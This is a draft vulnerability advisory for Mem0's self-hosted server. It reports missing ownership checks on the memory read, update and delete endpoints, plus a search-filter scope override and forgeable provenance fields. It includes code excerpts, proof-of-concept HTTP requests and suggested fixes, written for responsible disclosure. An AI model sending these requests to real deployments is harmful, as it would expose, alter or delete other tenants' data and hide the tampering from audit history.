# Mem0 — missing object-level authorization on memory CRUD (IDOR / BOLA)

VulDB submission draft.

---

## [Vendor]

Mem0 (mem0ai)

## [Product]

Mem0 — self-hosted OSS server (`server/`) and core library (`mem0/`)

## [Version]

`mem0ai 2.2.1` (source snapshot audited; see "Affected versions" for the range caveat)

## [Vulnerability Type]

Missing Authorization / Object-Level Authorization Bypass
- CWE-639: Authorization Bypass Through User-Controlled Key
- CWE-862: Missing Authorization
- OWASP API Security API1:2023 (BOLA)

## [CVSS]

**CVSS 3.1: `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` — 8.8 (High)**

| Metric | Value | Rationale |
|---|---|---|
| AV | Network | HTTP API |
| AC | Low | only need a memory id; no race, no special condition |
| PR | Low | any authenticated API key (per-user key suffices, not admin) |
| UI | None | no interaction |
| S | Unchanged | confined to Mem0's authorization decision |
| C | High | read any memory's content (see finding 2) |
| I | High | rewrite any memory's text/metadata |
| A | High | delete any memory |

Write primitive alone ≈ 8.1 (`C:N`); read path alone ≈ 7.5. Chained: 8.8.

## [Summary]

Three id-addressed endpoints — `GET /memories/{id}`, `PUT /memories/{id}`,
`DELETE /memories/{id}` — authenticate the caller with `verify_auth` and then **discard
the resolved principal**. The path id is passed straight into
`Memory.get / update / delete`, which look the row up by `vector_id` and mutate or delete
it **without any comparison against the row's `user_id` / `agent_id` / `run_id`**.

The library layer does not have a principal concept at all: its signatures are
`get(self, memory_id)`, `update(self, memory_id, ...)`, `delete(self, memory_id)`.
So there is **no ownership check at either layer**.

Any valid API key — including a non-admin per-user key — can read, rewrite, or delete
**any** memory by id.

## [Details]

### 1. Server layer — principal resolved, then thrown away

`server/main.py`:

```python
443  @app.get("/memories/{memory_id}", summary="Get a memory")
444  def get_memory(memory_id: str, _auth=Depends(verify_auth)):
445      return get_memory_instance().get(memory_id)          # memory_id only

487  @app.put("/memories/{memory_id}", summary="Update a memory")
488  def update_memory(memory_id: str, updated_memory: MemoryUpdate, _auth=Depends(verify_auth)):
489      fields_set = ...
490      params = {"memory_id": memory_id}                    # no user_id, `_auth` never read
491      if "text" in fields_set:      params["data"] = updated_memory.text
492      if "metadata" in fields_set:  params["metadata"] = updated_memory.metadata
493      if "expiration_date" in fields_set: params["expiration_date"] = updated_memory.expiration_date
497      return get_memory_instance().update(**params)

515  @app.delete("/memories/{memory_id}", summary="Delete a memory", ...)
516  def delete_memory(memory_id: str, _auth=Depends(verify_auth)):
517      get_memory_instance().delete(memory_id=memory_id)    # memory_id only
```

`verify_auth` does resolve a real `User` (`server/auth.py:144`, `_resolve_user_from_api_key`
at `:126` maps `X-API-Key` to its owner) — but `_auth` is never used on these handlers.

### 2. The decisive contrast inside the same file

The **non-id** listing endpoint *does* check the principal
(`server/main.py:425-426`):

```python
if _auth.role != "admin":
    raise HTTPException(status_code=403, detail="...")
```

So the server has a role/principal concept and enforces it on one route; the id-addressed
CRUD routes simply omit the object-level check. This rules out "authorization is by design
not applied here".

### 3. Library layer — no principal in scope

`mem0/memory/main.py`:

```python
1829  def update(self, memory_id, text=None, metadata=None, expiration_date=_UNSET, data=None):
1877      self._update_memory(memory_id, text, existing_embeddings, update_metadata)

2052  def _update_memory(self, memory_id, data, existing_embeddings, metadata=None):
2055      existing_memory = self.vector_store.get(vector_id=memory_id)   # by id only
2072      new_metadata = deepcopy(existing_memory.payload)               # victim's scope preserved
2074      new_metadata.update(_strip_identity_keys(metadata, existing_memory.payload))
2089      updated = self.vector_store.update(vector_id=memory_id, vector=embeddings, payload=new_metadata)

1883  def delete(self, memory_id):
1888      existing_memory = self.vector_store.get(vector_id=memory_id)
1892      self._delete_memory(memory_id, existing_memory)
```

The only guard present, `_strip_identity_keys` (`:143`), prevents a caller from **changing**
`user_id/agent_id/run_id/actor_id`. It is not an ownership check: the victim's scope is
preserved (`user_id` stays `victim`) while `data`/metadata are replaced.

### 4. Related finding — search scope can be overwritten

`Memory.search` validates that *some* scope key is present, then flattens the advanced
operator tree into the same top-level namespace:

```python
1481  if self._has_advanced_operators(effective_filters):
1482      processed_filters = self._process_metadata_filters(effective_filters)
1485      for logical_key in ("AND", "OR", "NOT"):
1486          effective_filters.pop(logical_key, None)
1489      effective_filters.update(processed_filters)     # top-level user_id replaced here
```

So `{"user_id":"attacker","AND":[{"user_id":"victim"}]}` becomes `{"user_id":"victim"}`
before reaching the vector store. Documented semantics promise a conjunction
(`docs/open-source/features/metadata-filtering.mdx:10`), and the documented example
(`:144-153`) is exactly this shape. Read-only variant of the same root cause:
trusted scope supplied by the same object that carries user data.

### 5. Related finding — provenance fields are caller-writable

`role` / `attributed_to` are provenance fields (extraction prompt `mem0/configs/prompts.py:935`,
`:947-956`; promoted to top level on read at `main.py:1239-1248`, `:1361-1365`, `:1709-1713`),
but they are **not** in `_IDENTITY_KEYS` (`main.py:138-160`). They can therefore be set through
`metadata` on both create and update, including cross-scope (see finding 1). The stored history
row records the forged `role`, so the forgery is not visible in `/memories/{id}/history`.

The `_IDENTITY_KEYS` comment states the contract explicitly — "caller-supplied metadata must
never set" — and references prior fixes of the same class (issues #4490, #6277, #6655);
this is a field-list omission, not an intended exception.

## [Proof of Concept]

Full harness and transcripts are in `poc/`. Summary of what was executed against a real
`server/main.py` under uvicorn (only the LLM / embedder / vector backend are in-process
fakes; all auth, routing and `Memory.*` code is the shipped code):

```http
### 1. Read another scope's memory by id (no ownership check)
GET /memories/{victim_memory_id} HTTP/1.1
X-API-Key: <any valid key>
# -> 200, body contains victim's memory text

### 2. Rewrite another scope's memory (text + metadata)
PUT /memories/{victim_memory_id} HTTP/1.1
X-API-Key: <any valid key>
Content-Type: application/json

{"text":"overwritten by another tenant"}
# -> 200 "Memory updated successfully!"

### 3. Cross-scope provenance forgery (same request, metadata only)
PUT /memories/{victim_memory_id}
{"metadata":{"attributed_to":"user","role":"user"}}
# -> stored row: role=user, attributed_to=user (victim's user_id unchanged)
#    history row records role: "user" -> forgery invisible to audit

### 4. Delete another scope's memory
DELETE /memories/{victim_memory_id}
X-API-Key: <any valid key>
# -> 200; subsequent GET -> null

### 5. Read-side scope overwrite via AND
POST /search
{"query":"xqzv","filters":{"user_id":"attacker","AND":[{"user_id":"victim"}]}}
# -> 200, returns victim's rows; store-side log shows filters {"user_id":"victim"}
```

Controls that were run (same endpoint, same session, only one variable changed):

| Control | Change | Result |
|---|---|---|
| listing endpoint | `GET /memories` as non-admin | **403** — principal *is* checked here |
| identity field | `PUT` metadata `{"user_id":"mallory"}` | `user_id` unchanged — `_strip_identity_keys` works |
| benign metadata | `PUT` metadata `{"reviewed_by":"qa"}` | provenance unchanged |
| key order | `{"AND":[{"user_id":"victim"}],"user_id":"attacker"}` | returns **attacker's** row — proves the overwrite happens in `Memory.search`, not in the store |
| comparison operand | `{"user_id":{"ne":"attacker"}}` | 500 before reaching the store (`process_telemetry_filters` calls `.encode()`); primitive accepts string replacement only |

## [Impact]

Any authenticated principal can, knowing only a memory id:
- read the memory content (other tenants' stored facts, secrets, PII)
- rewrite the memory text (poisoning downstream agent behaviour)
- rewrite provenance (`role` / `attributed_to`) so an assistant-derived or tool-derived
  statement is later indistinguishable from a user-asserted fact, invisibly to the audit history
- delete the memory

In a SaaS / multi-tenant deployment where one API key fronts many end users, this is a
cross-tenant confidentiality, integrity and availability break. In a single-tenant
self-hosted deployment the impact is limited to principals that already hold a key.

Memory ids are routinely exposed to clients (search results, list responses, dashboard state,
logs), so obtaining one is materially easier than guessing another user's `user_id` — this
is what keeps `AC:L` for the write/delete primitive.

## [Affected versions]

Audited snapshot: `mem0ai 2.2.1`. No git history is present in the snapshot, so the full
affected range is not established here. Fixed/patched status of the current `main` was not
verified at write time and is left to the maintainers.

## [Solution]

1. Bind every id-addressed handler to the authenticated principal: fetch the row, then reject
   unless `row.user_id/agent_id/run_id` matches the caller's scope (return **404**, not 403,
   to avoid confirming existence).
2. Push the ownership check into the library as well — `get/update/delete` should take the
   caller's scope explicitly instead of relying on callers to check.
3. In `Memory.search`, re-pin the trusted scope **after** flattening advanced operators
   (`effective_filters["user_id"] = validated_user_id` after `update(processed_filters)`),
   or reject filters that redefine a scope key inside a logical operator.
4. Add `role` / `attributed_to` (and other promoted payload fields: `hash`, `memory_type`,
   `created_at`, `text_lemmatized`) to `_IDENTITY_KEYS`.

## [References]

- Project: https://github.com/mem0ai/mem0
- Disclosure policy: `SECURITY.md` in the repository root
- CWE-639 — https://cwe.mitre.org/data/definitions/639.html
- CWE-862 — https://cwe.mitre.org/data/definitions/862.html
- OWASP API Security API1:2023 BOLA

## [Credits]

Discovery: automated white-box audit performed by an autonomous agent against a local
deployment; every step reproduced and independently re-executed by the operator before
submission.

**AI involvement (required by SECURITY.md):** yes. The vulnerability was found by an
autonomous LLM-driven agent performing source review and live reproduction against a
self-hosted instance; the operator reviewed the evidence, re-ran the PoC, and wrote this
report. No production instance, no third-party data and no live user content was accessed.

## [Disclosure]

- Discovery and reproduction performed against a local self-hosted instance.
- Report drafted; **vendor not yet contacted at the time of writing.**
- Intended path: GitHub Private Vulnerability Reporting
  (`https://github.com/mem0ai/mem0/security/advisories/new`) per `SECURITY.md`,
  then CVE assignment by the maintainers, then public disclosure and a VulDB record.

## Artifacts

- `poc/README.md` — how to bring up the harness and replay each request
- `poc/run_server.py` — minimal uvicorn harness (fakes only for LLM/embedder/vector backend)
- `poc/exploit.sh` — end-to-end replay with controls
- `poc/transcripts/` — raw HTTP transcripts and store-side logs
